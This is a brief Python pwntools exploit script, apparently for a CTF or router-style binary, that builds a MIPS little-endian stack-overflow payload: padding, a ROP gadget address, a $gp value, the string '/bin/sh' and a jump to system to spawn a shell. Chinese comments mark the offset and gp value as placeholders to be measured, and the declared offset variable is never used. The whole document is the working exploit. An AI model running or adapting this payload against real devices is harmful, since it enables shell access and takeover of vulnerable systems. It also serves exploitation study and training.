from pwn import *
context.arch = 'mips'
context.endian = 'little'

offset = 260          # 需实测替换
gp_value = 0x5dee20 # 替换为实际安全值

payload = b"A" * (0x18+4)
payload += p32(0x0040e7e4)        # gadget
payload += p32(0x41414141)        # padding
payload += p32(0x41414141)        # padding
payload += p32(0x41414141)        # padding
payload += p32(gp_value)          # $gp
payload += p32(0x41414141)        # padding
payload += b"/bin"                # 前4字节，$a0指向此处
payload += b"/sh\x00"             # 后4字节
payload += p32(0x00483FE0)        # system


